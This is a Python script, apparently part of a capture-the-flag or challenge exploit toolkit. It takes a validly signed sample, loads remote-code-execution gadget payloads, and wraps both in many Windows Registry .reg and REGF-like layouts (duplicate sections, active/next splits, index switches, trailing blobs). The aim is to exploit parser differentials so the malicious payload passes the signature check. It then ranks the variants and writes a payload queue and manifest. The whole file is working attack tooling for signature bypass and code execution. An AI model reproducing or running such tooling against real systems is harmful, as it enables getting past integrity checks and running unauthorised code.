#!/usr/bin/env python3
"""Build a compact queue for Windows Registry .reg/hive-style parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-registry-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def reg_quote(data: bytes) -> str:
    return data.decode("ascii").replace("\\", "\\\\").replace('"', '\\"')


def comma_hex(data: bytes, multiline: bool = False) -> str:
    parts = [f"{byte:02x}" for byte in data]
    if not multiline or len(parts) <= 24:
        return ",".join(parts)
    lines = []
    while parts:
        chunk, parts = parts[:24], parts[24:]
        suffix = ",\\" if parts else ""
        lines.append(",".join(chunk) + suffix)
    return "\n  ".join(lines)


def reg_line(name: str, value: bytes, value_mode: str) -> str:
    if value_mode == "quoted":
        return f'"{name}"="{reg_quote(value)}"'
    if value_mode == "hex2":
        raw = value.decode("ascii").encode("utf-16le") + b"\x00\x00"
        return f'"{name}"=hex(2):{comma_hex(raw)}'
    if value_mode == "hexraw":
        return f'"{name}"=hex:{comma_hex(value)}'
    if value_mode == "multiline_hex2":
        raw = value.decode("ascii").encode("utf-16le") + b"\x00\x00"
        return f'"{name}"=hex(2):{comma_hex(raw, multiline=True)}'
    raise ValueError(f"unknown registry value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> str:
    return "\n".join(reg_line(name, value, value_mode) for name, value in fields)


def regedit4_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    parts = ["REGEDIT4\n"]
    for idx, group in enumerate(groups):
        parts.append(f"\n[HKEY_CURRENT_USER\\Software\\CucumberFarm\\Save{idx}]\n{fields_text(group, value_mode)}\n")
    return "".join(parts).encode("ascii")


def regedit5_utf16_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    parts = ["Windows Registry Editor Version 5.00\n"]
    for idx, group in enumerate(groups):
        parts.append(f"\n[HKEY_CURRENT_USER\\Software\\CucumberFarm\\Save{idx}]\n{fields_text(group, value_mode)}\n")
    return b"\xff\xfe" + "".join(parts).encode("utf-16le")


def duplicate_section_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    parts = ["Windows Registry Editor Version 5.00\n"]
    for group in groups:
        parts.append(f"\n[HKEY_CURRENT_USER\\Software\\CucumberFarm\\Save]\n{fields_text(group, value_mode)}\n")
    return "".join(parts).encode("ascii")


def subkey_blocks_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    names = ["Current", "Next", "Archive"]
    parts = ["Windows Registry Editor Version 5.00\n\n[HKEY_CURRENT_USER\\Software\\CucumberFarm]\n\"Active\"=\"Next\"\n\"ActiveIndex\"=\"1\"\n"]
    for idx, group in enumerate(groups):
        parts.append(f"\n[HKEY_CURRENT_USER\\Software\\CucumberFarm\\{names[idx % len(names)]}]\n{fields_text(group, value_mode)}\n")
    return "".join(parts).encode("ascii")


def value_list_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    parts = ["Windows Registry Editor Version 5.00\n\n[HKEY_CURRENT_USER\\Software\\CucumberFarm\\Values]\n"]
    for idx, group in enumerate(groups):
        renamed = [(f"{name}{idx}", value) for name, value in group]
        parts.append(fields_text(renamed, value_mode) + "\n")
    parts.append('"ActiveIndex"="1"\n')
    return "".join(parts).encode("ascii")


def regf_overlay_body(groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    text = duplicate_section_body(groups, value_mode)
    header = b"regf" + b"\x00" * 508
    return header + text


def make_registry(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    if container_kind == "regedit4_ansi":
        return regedit4_body(groups, value_mode)
    if container_kind == "regedit5_utf16le":
        return regedit5_utf16_body(groups, value_mode)
    if container_kind == "duplicate_sections":
        return duplicate_section_body(groups, value_mode)
    if container_kind == "subkey_blocks":
        return subkey_blocks_body(groups, value_mode)
    if container_kind == "value_list":
        return value_list_body(groups, value_mode)
    if container_kind == "regf_overlay":
        return regf_overlay_body(groups, value_mode)
    if container_kind == "trailing_blob":
        first = groups[:1] or [[]]
        rest = groups[1:] or groups[:1]
        return regedit4_body(first, value_mode) + b"\n".join(fields_text(group, value_mode).encode("ascii") for group in rest)
    raise ValueError(f"unknown registry container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"regedit4_ansi", "duplicate_sections", "subkey_blocks", "value_list"}:
        value += 18
    if value_mode in {"quoted", "hex2"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1200
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_registry(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["regedit4_ansi", "regedit5_utf16le", "duplicate_sections", "subkey_blocks", "value_list", "regf_overlay", "trailing_blob"]
    value_modes = ["quoted", "hex2", "hexraw", "multiline_hex2"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "reg_valid_then_rce_values", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "reg_rce_then_valid_values", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "reg_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "reg_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "reg_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "reg_full_inner_valid_then_rce_values", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "reg_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "reg_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "reg_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_registry_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_registry",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Windows Registry .reg and REGF-like structures to target registry parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_registry_rank"] = idx
        rec["inner_registry_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
